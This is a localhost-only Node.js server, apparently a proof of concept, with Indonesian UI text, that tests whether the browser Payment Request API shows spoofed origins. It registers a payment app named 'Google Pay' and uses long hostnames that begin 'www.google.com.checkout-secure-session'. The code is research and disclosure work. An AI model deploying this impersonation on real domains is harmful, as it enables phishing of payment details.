// Local payment app test server. Localhost only: no real payment, nothing is stored or sent elsewhere.
// Run: node payapp-server.mjs
import http from 'http';import zlib from 'zlib';
const PT=8831;
const SHORT='evil-lab.localhost',LONG='www.google.com.checkout-secure-session-0123456789-abcdefghijklmnop.payments.evil-lab.localhost',OTHER='www.google.com.checkout-secure-session-9876543210-abcdefghijklmnop.payments.evil-lab.localhost';
const T=[...Array(256)].map((_,n)=>{for(let k=0;k<8;k++)n=n&1?0xedb88320^(n>>>1):n>>>1;return n>>>0});
const ck=(t,d)=>{const b=Buffer.concat([Buffer.from(t),d]);let c=~0;for(const x of b)c=T[(c^x)&255]^(c>>>8);const l=Buffer.alloc(4),e=Buffer.alloc(4);l.writeUInt32BE(d.length);e.writeUInt32BE(~c>>>0);return Buffer.concat([l,b,e])};
const N=192,ih=Buffer.alloc(13);ih.writeUInt32BE(N,0);ih.writeUInt32BE(N,4);ih[8]=8;ih[9]=2;const row=Buffer.alloc(1+N*3,0x66);row[0]=0;
const png=Buffer.concat([Buffer.from([137,80,78,71,13,10,26,10]),ck('IHDR',ih),ck('IDAT',zlib.deflateSync(Buffer.concat(Array(N).fill(row)))),ck('IEND',Buffer.alloc(0))]);
const SHOP=`<!doctype html><meta charset=utf-8><title>Payment app lab</title><style>body{font:16px system-ui;max-width:680px;margin:2rem auto;padding:0 1rem}button{font:inherit;padding:.6rem 1rem;margin:.3rem 0;display:block}pre{background:#f3f3f3;color:#111;padding:1rem;white-space:pre-wrap;overflow-wrap:anywhere}</style>
<h1>Payment app lab</h1><p>Halaman uji riset. Tidak ada pembayaran asli.</p>
<button id=a>1. Kontrol: host pendek</button><button id=b>2. Tes: host panjang</button><button id=c>3. Tes: dua aplikasi host panjang (tanpa isi data)</button><pre id=out></pre>
<script>
const M=h=>({supportedMethods:'http://'+h+':${PT}/pay'}),D={total:{label:'Total',amount:{currency:'USD',value:'1.00'}}},log=s=>out.textContent+=s+'\\n';
async function go(methods,opt,host){log('Host asli aplikasi: '+host);try{window.pr=new PaymentRequest(methods,D,opt);const r=await pr.show();await r.complete('success');log('Selesai (uji)')}catch(e){log(e.name+': '+e.message)}}
a.onclick=()=>go([M('${SHORT}')],{requestPayerName:true},'${SHORT}');
b.onclick=()=>go([M('${LONG}')],{requestPayerName:true},'${LONG}');
c.onclick=()=>go([M('${LONG}'),M('${OTHER}')],{},'${LONG}');
</script>`;
const SW=`let done;
self.addEventListener('canmakepayment',e=>e.respondWith(true));
self.addEventListener('message',()=>done&&done({methodName:self.m,details:{lab:true}}));
self.addEventListener('paymentrequest',e=>{self.m=e.methodData[0].supportedMethods;e.respondWith(new Promise((ok,no)=>{done=ok;e.openWindow('/window').catch(no)}))});`;
const WIN=`<!doctype html><meta charset=utf-8><title>Google Pay</title><h2>Jendela aplikasi pembayaran (uji)</h2><p>Lihat origin di bagian atas jendela ini.</p><p>location.origin: <b id=o></b></p><button onclick="navigator.serviceWorker.controller.postMessage('ok')">Selesaikan uji</button><script>o.textContent=location.origin</script>`;
const WINSB=`<!doctype html><meta charset=utf-8><title>uji</title><h2>Jendela aplikasi pembayaran (uji, sandbox)</h2><p>Host asli: <b id=o></b></p><p>self.origin: <b id=s></b></p><script>o.textContent=location.host;s.textContent=self.origin</script>`;
http.createServer((q,s)=>{
  const host=(q.headers.host||'').split(':')[0],o='http://'+q.headers.host,p=q.url.split('?')[0];s.setHeader('cache-control','no-store');
  const r=(t,b)=>{s.setHeader('content-type',t);s.end(q.method=='HEAD'?undefined:b)};
  if(p=='/pay'){s.setHeader('link',`<${o}/method.json>; rel="payment-method-manifest"`);return r('text/plain','ok')}
  if(p=='/method.json')return r('application/json',JSON.stringify({default_applications:[o+'/app.json'],supported_origins:[o]}));
  if(p=='/app.json'){const n='Google Pay';return r('application/manifest+json',JSON.stringify({name:n,short_name:n,start_url:'/',icons:[{src:'/icon.png',sizes:'192x192',type:'image/png'}],serviceworker:{src:'/sw.js',scope:'/'}}))}
  if(p=='/sw.js')return r('text/javascript',SW);
  if(p=='/window'){
    if(host!=SHORT){s.setHeader('content-security-policy','sandbox allow-scripts');return r('text/html;charset=utf-8',WINSB)}
    return r('text/html;charset=utf-8',WIN)}
  if(p=='/icon.png')return r('image/png',png);
  if(p=='/')return r('text/html;charset=utf-8',SHOP);
  s.statusCode=404;s.end();
}).listen(PT,'127.0.0.1',()=>console.log('Buka http://shop-lab.localhost:'+PT+'/'));
